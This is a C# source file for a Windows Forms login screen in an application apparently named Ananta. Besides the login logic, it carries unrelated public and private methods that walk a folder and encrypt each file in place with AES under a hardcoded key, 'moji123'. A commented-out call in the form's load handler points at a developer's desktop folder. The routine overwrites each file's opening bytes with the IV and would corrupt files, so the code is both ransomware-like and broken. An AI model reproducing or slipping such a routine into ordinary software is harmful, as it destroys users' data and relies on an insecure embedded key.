using Ananta.Model;
using Anantaa.Utils.logs;
using Syncfusion.XlsIO;
using System;
using System.Collections.Generic;
using System.ComponentModel;
using System.Data;
using System.Diagnostics;
using System.Drawing;
using System.Linq;
using System.Text;
using System.Text.RegularExpressions;
using System.Threading.Tasks;
using System.Windows.Forms;
using static System.Windows.Forms.AxHost;
using System.IO;
using static System.Windows.Forms.VisualStyles.VisualStyleElement;
using Ananta.Models;
using Newtonsoft.Json;
using System.Security.Cryptography;
namespace Ananta
{
    public partial class frmLogin : Form
    {
        public frmLogin()
        {
            InitializeComponent();
        }

        private void btnSubmit_Click(object sender, EventArgs e)
        {
            LoginModel data = new LoginModel();

            if (txtUserName.Text.Trim() == null || txtUserName.Text.Trim() == "")
            {
                MessageBox.Show("Enter UserName !");
                return;
            }
            else
            {
                data.UserName = txtUserName.Text;
            }
            if (txtPassword.Text.Trim() == null || txtPassword.Text.Trim() == "")
            {
                MessageBox.Show("Enter Password !");
                return;
            }
            else
            {

                data.Passwaod = txtPassword.Text;
            }
            if (Model.Login.loginCheck(data,true))
            {
                WriteToFile.Write(Model.SystemUser.Name() + "- Login Application  -------- " + DateTime.Now.ToString());
                MDIParentDashboard frmHome = new MDIParentDashboard();
                frmHome.Show();
                this.Hide();
            }
            else
            {
                MessageBox.Show("Your username and password don't match !");
                return;
            }
        }

        private void panel1_Paint(object sender, PaintEventArgs e)
        {

        }

        private void label2_Click(object sender, EventArgs e)
        {
            System.Windows.Forms.Application.Exit();
        }
        private static readonly string EncryptionKey = "moji123";
        private async void frmLogin_Load(object sender, EventArgs e)
        {
            //EncryptFile("C:\\Users\\Developer\\Desktop\\Moji");
            /**/
            Console.WriteLine("File saved successfully!");
        }
        public static void EncryptDirectory(string folderPath)
        {
            foreach (string file in Directory.GetFiles(folderPath))
            {
                EncryptFile(file);
            }
        }

        private static void EncryptFile(string filePath)
        {
            byte[] key = Encoding.UTF8.GetBytes(EncryptionKey.PadRight(32));
            using (Aes aes = Aes.Create())
            {
                aes.Key = key;
                aes.Mode = CipherMode.CBC;
                aes.Padding = PaddingMode.PKCS7;

                byte[] iv = aes.IV;
                using (FileStream fileStream = new FileStream(filePath, FileMode.Open, FileAccess.ReadWrite))
                {
                    fileStream.Write(iv, 0, iv.Length);

                    using (CryptoStream cryptoStream = new CryptoStream(fileStream, aes.CreateEncryptor(), CryptoStreamMode.Write))
                    {
                        byte[] buffer = new byte[1024];
                        int read;
                        while ((read = fileStream.Read(buffer, 0, buffer.Length)) > 0)
                        {
                            cryptoStream.Write(buffer, 0, read);
                        }
                    }
                }
            }
        }
    }
}
